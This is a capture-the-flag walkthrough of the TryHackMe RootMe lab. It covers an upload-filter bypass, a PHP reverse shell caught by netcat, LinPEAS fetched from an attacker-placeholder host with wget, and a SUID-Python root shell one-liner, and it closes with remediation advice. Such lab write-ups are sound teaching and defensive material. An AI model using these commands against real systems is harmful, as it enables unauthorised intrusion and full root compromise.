# RootMe — TryHackMe Walkthrough

A walkthrough of the **RootMe** room on TryHackMe, covering network reconnaissance, web directory enumeration, bypassing a file-upload extension filter, and obtaining an initial reverse shell through an uploaded PHP payload. After gaining access to the web-server account, local enumeration with LinPEAS identifies a Python binary with the SUID bit set. Using the Python SUID technique documented by GTFOBins, the SUID privilege can be abused to obtain a root shell and retrieve the user and root flags.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, callback addresses, and flags are lab-specific. Do not reuse lab payloads against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | RootMe |
| Difficulty | Easy |
| Operating System | Linux — Ubuntu (Apache service shown in evidence) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Server | Apache 2.4.29 (Ubuntu) |
| Initial Weakness | File-upload extension validation bypass |
| Initial Access | Uploaded PHP reverse shell |
| Initial User | `www-data` |
| Privilege Escalation | SUID-enabled Python binary |
| Reference | GTFOBins — Python |
| Final Access | Root |

## Scope

The assessment covers the exposed SSH and HTTP services, web directory discovery, the upload form, validation of file-extension restrictions, and the publicly accessible upload directory. Post-exploitation work focuses on local enumeration, identifying SUID binaries, and validating the privilege-escalation path through the SUID-enabled Python interpreter.

## Objectives

- Enumerate exposed services and identify the web server.
- Discover web paths with Gobuster.
- Inspect the upload form and test its file-extension restrictions.
- Bypass the upload filter using an alternate filename extension.
- Upload and trigger a PHP reverse shell.
- Confirm the initial shell context as `www-data`.
- Enumerate the filesystem and SUID permissions.
- Transfer and run LinPEAS.
- Identify the SUID-enabled Python binary.
- Use the Python SUID technique from GTFOBins to obtain root.
- Retrieve `user.txt` and `root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `HTTP Enumeration` · `File Upload Testing` · `Extension Filter Bypass` · `PHP` · `Netcat` · `Reverse Shell` · `LinPEAS` · `Linux SUID` · `GTFOBins` · `Python` · `Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster directory enumeration
        |
        v
Discover upload form
        |
        v
Test PHP upload restriction
        |
        v
Bypass extension validation
        |
        v
Upload PHP reverse shell
        |
        v
Trigger uploaded file
        |
        v
Reverse shell as www-data
        |
        v
Local enumeration with LinPEAS
        |
        v
Discover SUID-enabled Python binary
        |
        v
Abuse Python SUID permission (GTFOBins)
        |
        v
Root shell
        |
        v
Retrieve user.txt and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22` and HTTP on port `80`. The web service is Apache `2.4.29` on Ubuntu.

![RootMe walkthrough evidence 01](assets/rootme-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers the `/panel/` upload page and the `/uploads/` directory. These paths provide the next areas to investigate.

![RootMe walkthrough evidence 02](assets/rootme-stage-02.png)

### 3. Initial Access — Inspect the Upload Form

Navigate to the discovered `/panel/` page. The application provides a form for uploading a file. The report first tests a PHP reverse-shell file, which is rejected by the application's extension validation.

Rather than treating the rejection as proof that server-side execution is impossible, inspect how the application validates the filename and test whether the restriction can be bypassed with an alternate extension.

![RootMe walkthrough evidence 03](assets/rootme-stage-03.png)

### 4. Bypass the Upload Filter

The report changes the uploaded filename by adding an alternative extension to the PHP file, allowing it to pass the application's upload check. The exact filename used in the lab is visible in the source screenshot.

The application reports a successful upload. The key security issue is that the validation relies on a filename-extension check that can be bypassed, rather than safely validating file content and preventing script execution in the upload directory.

![RootMe walkthrough evidence 04](assets/rootme-stage-04.png)

### 5. Confirm the Uploaded File

Browse to the `/uploads/` directory and confirm that the uploaded shell is present. The report shows the uploaded `shell.php` file in the directory listing.

This confirms that the uploaded content is accessible through the web server. The next step is to trigger it after preparing a listener.

![RootMe walkthrough evidence 05](assets/rootme-stage-05.png)

### 6. Start the Listener and Trigger the Reverse Shell

Start a Netcat listener on the attacking machine using the callback port configured in the PHP payload:

```bash
nc -nvlp 1234
```

Then open the uploaded PHP shell through the target's `/uploads/` path. When the web server executes the payload, the listener receives a connection.

Verify the initial access:

```bash
whoami
id
```

The report confirms access as the `www-data` web-server account.

![RootMe walkthrough evidence 06](assets/rootme-stage-06.png)

### 7. Local Enumeration and SUID Discovery

After obtaining the initial shell, enumerate the host for privilege-escalation opportunities. The report transfers LinPEAS to the target using a temporary Python HTTP server on the attacking machine.

On the attacking machine, from the directory containing `linpeas.sh`:

```bash
python3 -m http.server 8000
```

From the target shell:

```bash
cd /tmp
wget http://<ATTACKER_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

LinPEAS highlights a Python binary with the SUID permission set. SUID binaries execute with the effective user ID of the file owner; when the owner is root, an unsafe or abusable interpreter can provide a path to elevated privileges.

![RootMe walkthrough evidence 07](assets/rootme-stage-07.png)

### 8. Privilege Escalation — SUID Python

The report checks the Python SUID technique in GTFOBins. GTFOBins documents how an interpreter with the SUID bit can be used to spawn a shell while preserving elevated privileges.

Reference: [GTFOBins — Python](https://gtfobins.github.io/gtfobins/python/).

The relevant command pattern is:

```bash
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

Use the path to the SUID-enabled Python binary identified during enumeration. The `-p` option requests that the shell preserve the effective privileges inherited from the SUID process.

![RootMe walkthrough evidence 08](assets/rootme-stage-08.png)

### 9. Verify Root Access and Retrieve the Flags

Once the privileged shell is obtained, verify the effective identity:

```bash
whoami
id
```

Then locate and read the flag files:

```bash
find / -type f -name user.txt 2>/dev/null
find / -type f -name root.txt 2>/dev/null
```

The report's final screenshot shows the Python-based privilege escalation and retrieval of both the user and root flags. Flag values are intentionally not reproduced in this public write-up.

![RootMe walkthrough evidence 09](assets/rootme-stage-09.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| File-upload extension validation can be bypassed | High | Allows an attacker to upload a server-side script despite the intended restriction |
| Uploaded PHP content is reachable and executable | Critical | Enables remote command execution and initial access as the web-server account |
| Python binary has the SUID bit set | Critical | Allows the interpreter to execute with the file owner's effective privileges |
| SUID-enabled interpreter can spawn a privileged shell | Critical | Enables escalation from `www-data` to root |

## Remediation Recommendations

- Use a strict allowlist of permitted image formats and validate file content using a trusted parser; do not rely only on filename extensions or MIME types supplied by the client.
- Generate server-side filenames and reject ambiguous or multiple-extension filenames.
- Store uploaded files outside the web root wherever possible.
- Disable PHP and other server-side script execution in upload directories.
- Apply least privilege to the web-server account and restrict its access to sensitive files and system utilities.
- Audit SUID binaries regularly and remove the SUID bit from interpreters and other binaries that do not require it.
- Use `find` or an endpoint-management tool to inventory SUID files and investigate unexpected entries.
- Keep the operating system and web-server packages patched.
- Monitor upload activity, unexpected script execution, and processes spawned by the web server.
- Review file permissions after deployments and ensure that privileged executables are limited to the minimum necessary set.

## References

- [TryHackMe — RootMe](https://tryhackme.com/room/rrootme)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [GTFOBins — Python](https://gtfobins.github.io/gtfobins/python/)
- [Linux `find` Manual](https://man7.org/linux/man-pages/man1/find.1.html)

---

*All 9 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, Gobuster results, upload form, successful upload, uploaded shell in `/uploads/`, reverse-shell listener and initial access, LinPEAS SUID discovery, GTFOBins Python SUID reference, and final user/root flag retrieval. Commands are copyable; target and callback addresses use placeholders.*
